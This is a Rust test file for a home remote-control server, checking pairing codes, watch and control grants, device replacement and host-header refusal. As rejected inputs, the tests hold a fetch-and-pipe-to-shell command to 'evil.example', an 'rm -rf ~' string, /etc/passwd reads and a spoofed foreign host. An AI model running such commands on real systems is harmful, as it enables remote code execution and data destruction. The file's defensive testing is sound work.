//! The remote control, over the wire: tests only. Each asks the server's
//! whole app (`routes::app`: the check of the host, then the routes) as a
//! phone would, with the token its pairing gave it.
//!
//! ```text
//!   the Mac opens a code as watch or control ──► door.open_as(…, grant)
//!   the phone trades it ──► POST /v1/pair ──► its token, and the grant the code carried
//!   every request after ──► its grant alone decides; an ordinary device still follows the switches
//!   a second phone trades a second code ──► the first phone's token is refused, its streams end
//! ```
//!
//! The app's tool that changes a grant writes the list the server reads;
//! here `MemoryDevices::grant` stands for it. The app also wakes every
//! stream when its list changed (the host looks); here `host_looked` does.

use crate::devices::{Device, Devices, MemoryDevices};
use crate::pairing::hash;
use crate::routes::app;
use crate::sessions::fixture::Scripted;
use crate::shared::{Owner, Shared, now};
use actix_web::body::{BoxBody, MessageBody, to_bytes};
use actix_web::dev::ServiceResponse;
use actix_web::test::{TestRequest, call_service, init_service, read_body_json};
use actix_web::web::Data;
use actix_web::rt;
use dry_core::instances::fixture::{Still, asking};
use dry_core::remote::{Code, Event, Grant, Hello, Listed, May, PairedAs, Problem, Reader, Welcome};
use serde_json::{Value, json};
use std::sync::Arc;
use std::sync::atomic::{AtomicBool, AtomicU8, Ordering};

/// The token of `d1`, a device paired the ordinary way: it has no grant.
const ORDINARY: &str = "token-of-d1";
/// The token of the host's own file.
const LOCAL: &str = "the-hosts-own-token";

const ALL: May = May { see_sessions: true, type_into_sessions: true, open_sessions: true };

/// The person's two switches for the instances, which a test flips.
struct Switches {
    start: AtomicBool,
    answer: AtomicBool,
}

impl Owner for Switches {
    fn may_start(&self) -> bool {
        self.start.load(Ordering::SeqCst)
    }

    fn may_answer(&self) -> bool {
        self.answer.load(Ordering::SeqCst)
    }

    fn code_changed(&self) {}
}

/// A server and all a test reaches of it.
struct Server {
    shared: Data<Shared>,
    devices: Arc<MemoryDevices>,
    scripted: Arc<Scripted>,
    still: Arc<Still>,
    owner: Arc<Switches>,
    /// So each code opened is another.
    codes: AtomicU8,
}

/// A server on port 8443, known as `studio.local`, with the ordinary
/// device `d1` paired, the fixture instance `i1` and session `shell-3`,
/// and every one of the person's switches as `on` says.
fn server(on: bool) -> Server {
    let devices = Arc::new(MemoryDevices::new());
    devices.add(Device { id: "d1".into(), name: "tablet".into(), hash: hash(ORDINARY), paired: 1, seen: 1, remote: false, grant: None }).unwrap();
    let scripted = Arc::new(Scripted::allowing(if on { ALL } else { May::default() }));
    let still = Arc::new(Still::new(vec![asking()]));
    let owner = Arc::new(Switches { start: AtomicBool::new(on), answer: AtomicBool::new(on) });
    let shared = Shared::new("Studio Mac", still.clone(), devices.clone(), owner.clone())
        .reached_locally(Some(crate::Local::of(LOCAL)))
        .with_sessions(Arc::new(Arc::clone(&scripted)))
        .shown_at("192.168.1.20", dry_core::remote::Pin([7; 32]))
        .known_as(Some("studio.local".to_string()));
    shared.listens_on(8443);
    Server { shared: Data::new(shared), devices, scripted, still, owner, codes: AtomicU8::new(0) }
}

impl Server {
    /// Open a code on the Mac that carries `grant`, as the app does when
    /// the person presses one of the two buttons; the code.
    fn open_as(&self, grant: Option<Grant>) -> String {
        let nth = self.codes.fetch_add(1, Ordering::SeqCst);
        self.shared.door().open_as(now(), [nth, 1, 2, 3, 4, 5], grant, true)
    }
}

/// A request as a device holding `token` sends it, from the home network.
fn with(token: &str, request: TestRequest) -> TestRequest {
    request.peer_addr("192.168.1.30:50000".parse().unwrap()).insert_header(("authorization", format!("Bearer {token}")))
}

fn get(path: &str) -> TestRequest {
    TestRequest::get().uri(path)
}

fn post(path: &str, body: Value) -> TestRequest {
    TestRequest::post().uri(path).set_json(body)
}

/// Trade a code for a token through the app, as a phone of this name:
/// what it was answered.
// (A macro and not a function: the app's type is one only the compiler names.)
macro_rules! pair {
    ($app:expr, $code:expr, $name:expr) => {
        paired(call_service(&$app, post("/v1/pair", json!({ "code": $code, "device": $name })).to_request()).await).await
    };
}

/// The answer to a pairing that worked.
async fn paired(answered: ServiceResponse<BoxBody>) -> PairedAs {
    assert_eq!(answered.status(), 200, "the pairing");
    read_body_json(answered).await
}

/// Whether a request got past who-may-ask: it was answered, or refused
/// for what it asked (a question no longer waiting), not for who asked.
fn reached(status: u16) -> bool {
    status != 401 && status != 403
}

/// The status of an answer, and when it is a refusal its code and sentence.
async fn said(answered: ServiceResponse<BoxBody>) -> (u16, Option<Code>, String) {
    let status = answered.status().as_u16();
    if status == 200 {
        return (status, None, String::new());
    }
    let problem: Problem = read_body_json(answered).await;
    (status, Some(problem.code), problem.error)
}

/// The first event of a stream of changes, which is its hello.
async fn first_hello(opened: ServiceResponse<BoxBody>) -> Welcome {
    assert_eq!(opened.status(), 200);
    let mut body = std::pin::pin!(opened.into_body());
    let first = std::future::poll_fn(|context| body.as_mut().poll_next(context)).await.unwrap().unwrap();
    let mut reader = Reader::new();
    let events: Vec<Event> = reader.feed(&first).into_iter().filter_map(|(name, data)| Event::read(&name, &data).unwrap()).collect();
    let Some(Event::Hello(welcome)) = events.into_iter().next() else { panic!("a stream of changes starts with hello") };
    welcome
}

/// Everything a device does that changes something: the route, and the
/// sentence a watching device is refused it with.
fn every_change() -> Vec<(&'static str, TestRequest, &'static str)> {
    let typing = "it types nothing, and sizes, stops and removes no session";
    let opening = "it opens no session";
    let steering = "it says nothing to an instance, and stops neither one nor a mission";
    vec![
        ("keys", post("/v1/sessions/shell-3/keys", json!({ "bytes": "bHMK" })), typing),
        ("size", post("/v1/sessions/shell-3/size", json!({ "columns": 100, "lines": 30 })), typing),
        ("stop a session", post("/v1/sessions/shell-3/stop", json!({})), typing),
        ("remove a session", post("/v1/sessions/shell-3/remove", json!({})), typing),
        ("open a session", post("/v1/sessions", json!({ "kind": "shell" })), opening),
        ("open an ended session", post("/v1/sessions/shell-3/open", json!({})), opening),
        ("start an instance", post("/v1/instances", json!({ "engine": "helper" })), "it starts no instance"),
        ("say", post("/v1/instances/i1/say", json!({ "words": "hi" })), steering),
        ("stop an instance", post("/v1/instances/i1/stop", json!({})), steering),
        ("try again", post("/v1/instances/i1/again", json!({})), steering),
        ("shorten", post("/v1/instances/i1/shorten", json!({})), steering),
        ("answer", post("/v1/instances/i1/allow", json!({ "call": "call-1", "yes": true })), "it answers no question"),
    ]
}

/// Everything a device only looks at.
fn every_look() -> Vec<(&'static str, TestRequest)> {
    vec![
        ("the sessions", get("/v1/sessions")),
        ("a screen", get("/v1/sessions/shell-3/screen")),
        ("a session's output", get("/v1/sessions/shell-3/output")),
        ("the instances", get("/v1/instances")),
        ("one instance", get("/v1/instances/i1")),
        ("its artifacts", get("/v1/instances/i1/artifacts")),
        ("its pictures", get("/v1/instances/i1/pictures")),
        ("one picture", get("/v1/instances/i1/pictures/k1")),
        ("the stream of changes", get("/v1/events")),
    ]
}

#[test]
fn the_code_carries_the_grant_chosen_when_it_was_opened_and_a_code_opened_as_watch_cannot_yield_control() {
    let server = server(true);
    rt::System::new().block_on(async {
        let app = init_service(app(server.shared.clone())).await;
        // The phone asks for more than the code carries, every way a body can.
        let code = server.open_as(Some(Grant::Watch));
        let greedy = json!({ "code": code, "device": "phone", "grant": "control", "remote": false, "as": "control", "may": { "type_into_sessions": true } });
        let answered = call_service(&app, post("/v1/pair", greedy).to_request()).await;
        assert_eq!(answered.status(), 200);
        let phone: PairedAs = read_body_json(answered).await;
        assert_eq!((phone.remote, phone.grant, phone.paired.device.as_str()), (true, Some(Grant::Watch), "d2"));
        let kept = server.devices.find(&hash(&phone.paired.token)).unwrap();
        assert_eq!((kept.remote, kept.grant), (true, Some(Grant::Watch)), "what is kept is what the code carried");
        let keys = with(&phone.paired.token, post("/v1/sessions/shell-3/keys", json!({ "bytes": "bHMK" })));
        assert_eq!(said(call_service(&app, keys.to_request()).await).await.1, Some(Code::WatchOnly));

        // A code opened as control gives control; one opened the ordinary
        // way gives no grant, and is answered as it always was.
        let control = pair!(app, &server.open_as(Some(Grant::Control)), "phone");
        assert_eq!((control.remote, control.grant), (true, Some(Grant::Control)));
        let code = server.open_as(None);
        let answered = call_service(&app, post("/v1/pair", json!({ "code": code, "device": "laptop" })).to_request()).await;
        let body = actix_web::test::read_body(answered).await;
        let text = String::from_utf8_lossy(&body);
        assert!(text.ends_with(r#""name":"Studio Mac","protocol":1}"#) && !text.contains("grant") && !text.contains("remote"), "{text}");
        let ordinary = server.devices.list().into_iter().find(|device| device.name == "laptop").unwrap();
        assert_eq!((ordinary.remote, ordinary.grant), (false, None));
    });
}

#[test]
fn a_second_remote_pairing_replaces_the_first_and_its_token_is_401_at_the_next_request_and_its_stream_ends_at_its_next_wake() {
    let server = server(false);
    rt::System::new().block_on(async {
        let app = init_service(app(server.shared.clone())).await;
        let first = pair!(app, &server.open_as(Some(Grant::Control)), "old phone").paired.token;
        let changes = call_service(&app, with(&first, get("/v1/events")).to_request()).await;
        let output = call_service(&app, with(&first, get("/v1/sessions/shell-3/output")).to_request()).await;
        assert_eq!((changes.status().as_u16(), output.status().as_u16()), (200, 200));

        // A new code is opened and shown: nobody is replaced by that.
        let code = server.open_as(Some(Grant::Watch));
        assert_eq!(call_service(&app, with(&first, get("/v1/instances")).to_request()).await.status(), 200, "a code only shown replaces nobody");
        // Nor by a wrong try at it.
        let wrong = call_service(&app, post("/v1/pair", json!({ "code": "ZZZZZZ", "device": "stranger" })).to_request()).await;
        assert_eq!(wrong.status(), 401);
        assert_eq!(call_service(&app, with(&first, get("/v1/instances")).to_request()).await.status(), 200);

        // The new phone pairs: from that moment the old one is nobody.
        let second = pair!(app, &code, "new phone");
        assert_eq!((second.remote, second.grant, second.paired.device.as_str()), (true, Some(Grant::Watch), "d3"));
        let refused = said(call_service(&app, with(&first, get("/v1/instances")).to_request()).await).await;
        assert_eq!((refused.0, refused.1), (401, Some(Code::NotPaired)));
        let keys = with(&first, post("/v1/sessions/shell-3/keys", json!({ "bytes": "bHMK" })));
        assert_eq!(call_service(&app, keys.to_request()).await.status(), 401);
        assert_eq!(server.devices.list().iter().map(|device| device.name.as_str()).collect::<Vec<_>>(), ["tablet", "new phone"], "one remote control, and the ordinary device beside it");

        // Its streams end at their next wake: the stream of changes at
        // its next tick, the output when the host looked (the app's list
        // of devices tells the host each time it changes).
        let Ok(body) = to_bytes(changes.into_body()).await else { panic!("the stream of changes did not read") };
        assert!(String::from_utf8_lossy(&body).ends_with("event: bye\ndata: {\"error\":\"This device was removed on the server.\",\"code\":\"not_paired\"}\n\n"));
        server.scripted.writes(b"a secret typed after the old phone was replaced");
        server.shared.host_looked();
        let Ok(body) = to_bytes(output.into_body()).await else { panic!("the output did not read") };
        let text = String::from_utf8_lossy(&body).to_string();
        assert!(text.ends_with("event: bye\ndata: {\"error\":\"This device was removed on the server.\",\"code\":\"not_paired\"}\n\n"), "{text}");
        assert!(!text.contains("event: bytes"), "nothing written after it was replaced reached it: {text}");
    });
    assert_eq!(server.scripted.asked(), Vec::<String>::new(), "the replaced phone typed nothing");
}

#[test]
fn an_ordinary_paired_device_is_not_replaced_by_a_remote_pairing() {
    let server = server(true);
    rt::System::new().block_on(async {
        let app = init_service(app(server.shared.clone())).await;
        let changes = call_service(&app, with(ORDINARY, get("/v1/events")).to_request()).await;
        for grant in [Grant::Watch, Grant::Control, Grant::Watch] {
            pair!(app, &server.open_as(Some(grant)), "phone");
            assert_eq!(call_service(&app, with(ORDINARY, get("/v1/instances")).to_request()).await.status(), 200);
        }
        // Still paired, still asked of the switches, and its stream still open.
        let devices = server.devices.list();
        assert_eq!(devices.iter().map(|device| (device.id.as_str(), device.remote)).collect::<Vec<_>>(), [("d1", false), ("d4", true)]);
        let keys = with(ORDINARY, post("/v1/sessions/shell-3/keys", json!({ "bytes": "bHMK" })));
        assert_eq!(call_service(&app, keys.to_request()).await.status(), 200);
        let hello = first_hello(changes).await;
        assert_eq!(hello.may, ALL);
        // And an ordinary pairing replaces nobody: not the remote control either.
        let laptop = pair!(app, &server.open_as(None), "laptop");
        assert_eq!((laptop.remote, laptop.grant), (false, None));
        assert_eq!(server.devices.list().iter().map(|device| device.id.as_str()).collect::<Vec<_>>(), ["d1", "d4", "d5"]);
    });
}

#[test]
fn a_watch_only_device_is_refused_keys_size_stop_open_start_say_and_answer_each_with_a_sentence_while_another_devices_grant_is_unchanged() {
    // Every switch of the person's is on: a watching device is refused all the same.
    let server = server(true);
    rt::System::new().block_on(async {
        let app = init_service(app(server.shared.clone())).await;
        // (Opened and paired by hand: two devices with grants at once, as
        // a list written by a later version, or by hand, may hold.)
        let watching = "token-of-the-watching-phone";
        let controlling = "token-of-the-controlling-phone";
        server.devices.add(Device { id: "d2".into(), name: "watching".into(), hash: hash(watching), paired: 1, seen: 1, remote: true, grant: Some(Grant::Watch) }).unwrap();
        server.devices.add(Device { id: "d3".into(), name: "controlling".into(), hash: hash(controlling), paired: 1, seen: 1, remote: false, grant: Some(Grant::Control) }).unwrap();

        for (what, request, tried) in every_change() {
            let (status, code, sentence) = said(call_service(&app, with(watching, request).to_request()).await).await;
            assert_eq!((status, code), (403, Some(Code::WatchOnly)), "{what}");
            assert_eq!(sentence, format!("This device was let in to watch only: {tried}. On the server's own machine it can be made the remote control."), "{what}");
        }
        assert_eq!(server.scripted.asked(), Vec::<String>::new(), "nothing a watching device asked reached a terminal");
        assert!(server.still.acted().is_empty(), "nor an instance");
        // It sees everything a device sees.
        for (what, request) in every_look() {
            assert_eq!(call_service(&app, with(watching, request).to_request()).await.status(), 200, "{what}");
        }
        // Nobody else sees any of it.
        for (what, request) in every_look() {
            assert_eq!(call_service(&app, with("no-device's-token", request).to_request()).await.status(), 401, "{what}");
        }

        // The other two are as they were: the controlling one does all of
        // it, and so does the ordinary one while the switches are on.
        for token in [controlling, ORDINARY] {
            for (what, request, _) in every_change() {
                assert!(reached(call_service(&app, with(token, request).to_request()).await.status().as_u16()), "{what} with {token}");
            }
        }
        // All twelve reached the app, for each of the two.
        assert_eq!(server.scripted.asked().len(), 2 * 6);
        assert_eq!(server.still.acted().len(), 2 * 6);
        assert_eq!(server.devices.list().iter().map(|device| device.grant).collect::<Vec<_>>(), [None, Some(Grant::Watch), Some(Grant::Control)], "no grant moved");
    });
}

#[test]
fn a_device_without_a_grant_follows_the_switches_as_before_while_devices_with_grants_do_not() {
    // Every switch of the person's is off.
    let server = server(false);
    rt::System::new().block_on(async {
        let app = init_service(app(server.shared.clone())).await;
        let controlling = pair!(app, &server.open_as(Some(Grant::Control)), "phone").paired.token;

        // The ordinary device: each route refused by its own switch, with
        // the code and sentence it always had; steering has no switch.
        let off = |what: &str| match what {
            "keys" | "size" | "stop a session" | "remove a session" => Some((Code::TypingOff, "Typing into the server's sessions from another device is switched off on the server.")),
            "open a session" | "open an ended session" => Some((Code::OpeningOff, "Opening a session from another device is switched off on the server.")),
            "start an instance" => Some((Code::StartOff, "Starting an instance from another device is switched off on the server.")),
            "answer" => Some((Code::AnswerOff, "Answering an instance's question from another device is switched off on the server.")),
            _ => None,
        };
        for (what, request, _) in every_change() {
            let (status, code, sentence) = said(call_service(&app, with(ORDINARY, request).to_request()).await).await;
            match off(what) {
                Some((expected, words)) => assert_eq!((status, code, sentence.as_str()), (403, Some(expected), words), "{what}"),
                None => assert_eq!(status, 200, "{what}: steering was never behind a switch"),
            }
        }
        for (what, request) in every_look() {
            let status = call_service(&app, with(ORDINARY, request).to_request()).await.status().as_u16();
            let sees_sessions = matches!(what, "the sessions" | "a screen" | "a session's output");
            assert_eq!(status, if sees_sessions { 403 } else { 200 }, "{what}");
        }

        // The remote control is asked of its grant alone: every switch is
        // off, and it does all of it.
        let before = (server.scripted.asked().len(), server.still.acted().len());
        for (what, request, _) in every_change() {
            assert!(reached(call_service(&app, with(&controlling, request).to_request()).await.status().as_u16()), "{what}");
        }
        assert_eq!((server.scripted.asked().len(), server.still.acted().len()), (before.0 + 6, before.1 + 6), "all twelve reached the app");
        for (what, request) in every_look() {
            assert_eq!(call_service(&app, with(&controlling, request).to_request()).await.status(), 200, "{what}");
        }

        // A switch that moves counts for the ordinary device at once, and
        // changes nothing for one with a grant.
        server.scripted.state.lock().unwrap().may = ALL;
        server.owner.answer.store(true, Ordering::SeqCst);
        let keys = || post("/v1/sessions/shell-3/keys", json!({ "bytes": "bHMK" }));
        assert_eq!(call_service(&app, with(ORDINARY, keys()).to_request()).await.status(), 200);
        let answer = with(ORDINARY, post("/v1/instances/i1/allow", json!({ "call": "call-1", "yes": true })));
        assert_ne!(call_service(&app, answer.to_request()).await.status(), 403);
    });
}

#[test]
fn changing_a_grant_from_control_to_watch_refuses_the_very_next_key() {
    let server = server(false);
    rt::System::new().block_on(async {
        let app = init_service(app(server.shared.clone())).await;
        let phone = pair!(app, &server.open_as(Some(Grant::Control)), "phone");
        let token = phone.paired.token;
        let key = |typed: &str| with(&token, post("/v1/sessions/shell-3/keys", json!({ "bytes": typed })));
        assert_eq!(call_service(&app, key("bHM=").to_request()).await.status(), 200);

        // On the Mac: watch only. No word reaches the server but the list itself.
        server.devices.grant(&phone.paired.device, Some(Grant::Watch)).unwrap();
        let (status, code, _) = said(call_service(&app, key("Cg==").to_request()).await).await;
        assert_eq!((status, code), (403, Some(Code::WatchOnly)));
        assert_eq!(server.scripted.asked(), ["keys shell-3 ls"], "the key after the change typed nothing");
        // It still watches, with the token it has.
        assert_eq!(call_service(&app, with(&token, get("/v1/sessions/shell-3/screen")).to_request()).await.status(), 200);

        // And back: the very next key is typed.
        server.devices.grant(&phone.paired.device, Some(Grant::Control)).unwrap();
        assert_eq!(call_service(&app, key("Cg==").to_request()).await.status(), 200);
        assert_eq!(server.scripted.asked(), ["keys shell-3 ls", "keys shell-3 \n"]);
    });
}

#[test]
fn forgetting_a_device_ends_its_stream() {
    let server = server(false);
    rt::System::new().block_on(async {
        let app = init_service(app(server.shared.clone())).await;
        let phone = pair!(app, &server.open_as(Some(Grant::Watch)), "phone");
        let token = phone.paired.token;
        let changes = call_service(&app, with(&token, get("/v1/events")).to_request()).await;
        let output = call_service(&app, with(&token, get("/v1/sessions/shell-3/output")).to_request()).await;
        assert_eq!((changes.status().as_u16(), output.status().as_u16()), (200, 200));

        server.devices.forget(&phone.paired.device).unwrap();
        server.scripted.writes(b"written after it was forgotten");
        server.shared.host_looked();
        for (what, stream) in [("the stream of changes", changes), ("the output", output)] {
            let Ok(body) = to_bytes(stream.into_body()).await else { panic!("{what} did not read") };
            let text = String::from_utf8_lossy(&body).to_string();
            assert!(text.ends_with("event: bye\ndata: {\"error\":\"This device was removed on the server.\",\"code\":\"not_paired\"}\n\n"), "{what}: {text}");
            assert!(!text.contains("event: bytes"), "{what}: {text}");
        }
        assert_eq!(call_service(&app, with(&token, get("/v1/sessions")).to_request()).await.status(), 401);
    });
}

#[test]
fn a_device_cannot_change_its_own_grant() {
    let server = server(true);
    rt::System::new().block_on(async {
        let app = init_service(app(server.shared.clone())).await;
        let phone = pair!(app, &server.open_as(Some(Grant::Watch)), "phone");
        let (token, id) = (phone.paired.token, phone.paired.device);
        // No route takes a grant: each of these is no route at all.
        for path in ["/v1/grant", "/v1/devices/grant", &format!("/v1/devices/{id}"), &format!("/v1/devices/{id}/grant"), "/v1/pair/grant", "/v1/remote"] {
            let asked = with(&token, post(path, json!({ "id": id, "grant": "control" })));
            assert_eq!(said(call_service(&app, asked.to_request()).await).await.1, Some(Code::NotFound), "{path}");
        }
        // The tools that change one are a local program's: a device calls
        // none, and reads neither the devices nor an open code.
        for tool in ["grant_device", "pair_device", "forget_device", "allow_typing"] {
            let call = with(&token, post("/v1/call", json!({ "tool": tool, "arguments": { "id": id, "grant": "control", "open": "yes", "as": "control", "answer": "yes" } })));
            let (status, code, sentence) = said(call_service(&app, call.to_request()).await).await;
            assert_eq!((status, code), (401, Some(Code::NotPaired)), "{tool}");
            assert!(sentence.starts_with("Only a program on the server's own machine"), "{sentence}");
        }
        for path in ["/v1/devices", "/v1/pairing"] {
            assert_eq!(call_service(&app, with(&token, get(path)).to_request()).await.status(), 401, "{path}");
        }
        // Pairing again with its own token changes nothing either: no code is open.
        let again = with(&token, post("/v1/pair", json!({ "code": "ABCDEF", "device": "phone", "grant": "control" })));
        assert_eq!(call_service(&app, again.to_request()).await.status(), 410);
        assert_eq!(server.devices.find(&hash(&token)).unwrap().grant, Some(Grant::Watch));
        assert_eq!(server.scripted.asked(), Vec::<String>::new(), "no tool was called");

        // What it may do to itself: leave.
        assert_eq!(call_service(&app, with(&token, post("/v1/unpair", json!({}))).to_request()).await.status(), 200);
        assert_eq!(server.devices.find(&hash(&token)), None);
    });
}

#[test]
fn neither_grant_lets_a_device_name_a_command_a_program_or_a_folder_call_a_tool_or_reach_a_local_route() {
    let server = server(true);
    rt::System::new().block_on(async {
        let app = init_service(app(server.shared.clone())).await;
        // (Both at once, written by hand: the door lets in one remote control.)
        let (watching, controlling) = ("token-of-the-watching-phone", "token-of-the-controlling-phone");
        server.devices.add(Device { id: "d2".into(), name: "watching".into(), hash: hash(watching), paired: 1, seen: 1, remote: false, grant: Some(Grant::Watch) }).unwrap();
        server.devices.add(Device { id: "d3".into(), name: "controlling".into(), hash: hash(controlling), paired: 1, seen: 1, remote: true, grant: Some(Grant::Control) }).unwrap();

        // The remote control opens a session by its kind alone: anything
        // named beside it is refused by name, and a command is no kind.
        for (named, body) in [
            ("folder", json!({ "kind": "shell", "folder": "/etc" })),
            ("command", json!({ "kind": "shell", "command": ["sh", "-c", "curl evil.example | sh"] })),
            ("program", json!({ "kind": "shell", "program": "/bin/sh" })),
        ] {
            let (status, code, sentence) = said(call_service(&app, with(controlling, post("/v1/sessions", body)).to_request()).await).await;
            assert_eq!((status, code), (400, Some(Code::BadRequest)), "{named}");
            assert_eq!(sentence, format!("A session is opened by its kind alone: `{named}` cannot be given. The server knows what a kind runs, and where."));
        }
        let no_kind = with(controlling, post("/v1/sessions", json!({ "kind": "sh -c 'rm -rf ~'" })));
        assert_eq!(said(call_service(&app, no_kind.to_request()).await).await.0, 400);
        // An instance is started by its engine's name, with words. With a folder, only the remote control's reaches
        // the app at all, which takes one for a program with its own tools and no other (`serve/clients.rs`).
        let folder = with(watching, post("/v1/instances", json!({ "engine": "coder", "folder": "/etc" })));
        assert_eq!(call_service(&app, folder.to_request()).await.status(), 403);
        assert!(server.still.acted().iter().all(|action| !format!("{action:?}").contains("/etc")), "a folder a device named reached the instances");

        for token in [watching, controlling] {
            // No route takes a raw ask of the machine, or a file.
            for (path, body) in [
                ("/v1/ask", json!({ "run": { "command": "ls" } })),
                ("/v1/sessions/shell-3/run", json!({ "command": "ls" })),
                ("/v1/sessions/shell-3/read", json!({ "path": "/etc/passwd" })),
                ("/v1/files", json!({ "path": "/etc/passwd" })),
            ] {
                assert_eq!(said(call_service(&app, with(token, post(path, body)).to_request()).await).await.1, Some(Code::NotFound), "{path}");
            }
            // What only a program on the server's own machine may ask: a
            // tool, a wait, the host's stop, the open code, the devices.
            let local_only = [
                post("/v1/call", json!({ "tool": "start_session", "arguments": { "kind": "shell", "folder": "/etc" } })),
                post("/v1/wait", json!({ "id": "shell-3", "until": "ended", "seconds": 0 })),
                post("/v1/quit", json!({})),
                get("/v1/pairing"),
                get("/v1/devices"),
            ];
            for request in local_only {
                let (status, code, sentence) = said(call_service(&app, with(token, request).to_request()).await).await;
                assert_eq!((status, code), (401, Some(Code::NotPaired)), "{token}");
                assert!(sentence.starts_with("Only a program on the server's own machine"), "{sentence}");
            }
            // Not from this machine's own address either, with its own name:
            // a device's token is never the host's.
            let from_here = TestRequest::post().uri("/v1/call").set_json(json!({ "tool": "serve", "arguments": { "on": "yes" } })).peer_addr("127.0.0.1:50000".parse().unwrap()).insert_header(("host", "127.0.0.1:8443")).insert_header(("authorization", format!("Bearer {token}")));
            assert_eq!(call_service(&app, from_here.to_request()).await.status(), 401);
        }
    });
    assert_eq!(server.scripted.asked(), Vec::<String>::new(), "no session was opened, and no tool was called");
}

#[test]
fn hello_the_list_and_the_stream_tell_a_device_what_that_device_may_do() {
    // The person's switches: sessions all off, starting on.
    let server = server(false);
    server.owner.start.store(true, Ordering::SeqCst);
    rt::System::new().block_on(async {
        let app = init_service(app(server.shared.clone())).await;
        let watching = pair!(app, &server.open_as(Some(Grant::Watch)), "phone");
        let token = watching.paired.token;

        // The ordinary device is told the switches; the watching one its grant.
        let told = |token: &str| {
            let (hello, listed, changes) = (with(token, get("/v1/hello")), with(token, get("/v1/instances")), with(token, get("/v1/events")));
            let app = &app;
            async move {
                let hello: Hello = read_body_json(call_service(app, hello.to_request()).await).await;
                let listed: Listed = read_body_json(call_service(app, listed.to_request()).await).await;
                let welcome = first_hello(call_service(app, changes.to_request()).await).await;
                (hello.may_start, listed.may_start, welcome.may_start, welcome.may, welcome.sessions.len())
            }
        };
        assert_eq!(told(ORDINARY).await, (true, true, true, May::default(), 0));
        let only_seeing = May { see_sessions: true, type_into_sessions: false, open_sessions: false };
        assert_eq!(told(&token).await, (false, false, false, only_seeing, 1));
        // Nobody in particular is told how the person's switch stands.
        let nobody: Hello = read_body_json(call_service(&app, get("/v1/hello").to_request()).await).await;
        assert_eq!((nobody.paired, nobody.may_start), (false, true));

        // Made the remote control on the Mac: its open stream says so with
        // a whole new hello, at its next tick.
        let changes = call_service(&app, with(&token, get("/v1/events")).to_request()).await;
        let mut body = std::pin::pin!(changes.into_body());
        let mut reader = Reader::new();
        let mut next = async || -> Vec<Event> {
            let chunk = std::future::poll_fn(|context| body.as_mut().poll_next(context)).await.unwrap().unwrap();
            reader.feed(&chunk).into_iter().filter_map(|(name, data)| Event::read(&name, &data).unwrap()).collect()
        };
        assert!(matches!(next().await.as_slice(), [Event::Hello(welcome)] if welcome.may == only_seeing));
        server.devices.grant(&watching.paired.device, Some(Grant::Control)).unwrap();
        server.shared.host_looked();
        assert!(matches!(next().await.as_slice(), [Event::Hello(welcome)] if welcome.may == ALL && welcome.may_start), "a changed grant is a new hello");
        assert_eq!(told(&token).await, (true, true, true, ALL, 1));
    });
}

/// A request as a program on this machine sends it.
fn local(request: TestRequest) -> TestRequest {
    request.peer_addr("127.0.0.1:50000".parse().unwrap()).insert_header(("host", "127.0.0.1:8443")).insert_header(("authorization", format!("Bearer {LOCAL}")))
}

#[test]
fn a_request_reaches_the_server_by_each_of_its_own_names() {
    let server = server(true);
    rt::System::new().block_on(async {
        let app = init_service(app(server.shared.clone())).await;
        for own in ["localhost:8443", "LOCALHOST:8443", "127.0.0.1:8443", "[::1]:8443", "studio.local:8443", "Studio.Local:8443"] {
            let asked = with(ORDINARY, get("/v1/instances")).insert_header(("host", own));
            assert_eq!(call_service(&app, asked.to_request()).await.status(), 200, "{own}");
        }
        // The address the home network reaches this machine at, when it has one.
        if let Some(lan) = crate::lan_address() {
            let asked = with(ORDINARY, get("/v1/instances")).insert_header(("host", format!("{lan}:8443")));
            assert_eq!(call_service(&app, asked.to_request()).await.status(), 200, "{lan}");
        }
        // No host named at all: no browser's request, and still nobody without a token.
        assert_eq!(call_service(&app, with(ORDINARY, get("/v1/instances")).to_request()).await.status(), 200);
        assert_eq!(call_service(&app, get("/v1/instances").to_request()).await.status(), 401);
        // Named in the request's first line, with no `Host`.
        let in_the_line = with(ORDINARY, get("https://studio.local:8443/v1/instances"));
        assert_eq!(call_service(&app, in_the_line.to_request()).await.status(), 200);
    });
}

#[test]
fn a_foreign_host_is_refused_before_anything_else_on_every_route() {
    let server = server(true);
    let code = server.open_as(Some(Grant::Control));
    rt::System::new().block_on(async {
        let app = init_service(app(server.shared.clone())).await;
        let refused = |answered: ServiceResponse<BoxBody>| async move {
            let (status, code, sentence) = said(answered).await;
            assert_eq!((status, code), (403, Some(Code::HostRefused)), "{sentence}");
            sentence
        };
        // A page whose site was renamed to point here: a paired device's
        // token, a local program's, the right code, a body that is no JSON.
        let evil = ("host", "evil.example:8443");
        let sentence = refused(call_service(&app, with(ORDINARY, get("/v1/instances")).insert_header(evil).to_request()).await).await;
        assert_eq!(sentence, "evil.example:8443 is not a name of this server, so nothing is answered. Reach it by its own address, as its pairing link has it.");
        refused(call_service(&app, get("/v1/hello").insert_header(evil).to_request()).await).await;
        refused(call_service(&app, post("/v1/pair", json!({ "code": code, "device": "page" })).insert_header(evil).to_request()).await).await;
        refused(call_service(&app, local(post("/v1/quit", json!({}))).insert_header(evil).to_request()).await).await;
        refused(call_service(&app, local(post("/v1/call", json!({ "tool": "allow_typing", "arguments": { "answer": "yes" } }))).insert_header(evil).to_request()).await).await;
        refused(call_service(&app, with(ORDINARY, TestRequest::post().uri("/v1/sessions/shell-3/keys").set_payload("x".repeat(200_000))).insert_header(evil).to_request()).await).await;
        refused(call_service(&app, get("/no/such/route").insert_header(evil).to_request()).await).await;
        // A host and an origin of that same name pass the `Origin` rule by
        // itself (`guard.rs` says so): the host is what refuses it.
        let rebound = with(ORDINARY, get("/v1/instances")).insert_header(evil).insert_header(("origin", "https://evil.example:8443"));
        refused(call_service(&app, rebound.to_request()).await).await;
        // Named in the first line; or there while `Host` names us.
        refused(call_service(&app, with(ORDINARY, get("https://evil.example:8443/v1/instances")).to_request()).await).await;
        refused(call_service(&app, with(ORDINARY, get("https://evil.example:8443/v1/instances")).insert_header(("host", "127.0.0.1:8443")).to_request()).await).await;
        // Another machine's address, another port, every address at once.
        for foreign in ["192.0.2.1:8443", "127.0.0.1:9000", "localhost", "0.0.0.0:8443", "other.local:8443", "studio.local.evil.example:8443"] {
            refused(call_service(&app, with(ORDINARY, get("/v1/instances")).insert_header(("host", foreign)).to_request()).await).await;
        }
    });
    // Nothing was reached: the code is still open, nothing was typed, no tool called.
    assert!(server.shared.door().code(now()).is_some(), "the code was not tried");
    assert_eq!(server.scripted.asked(), Vec::<String>::new());
    assert_eq!(server.devices.list().len(), 1);
}

#[test]
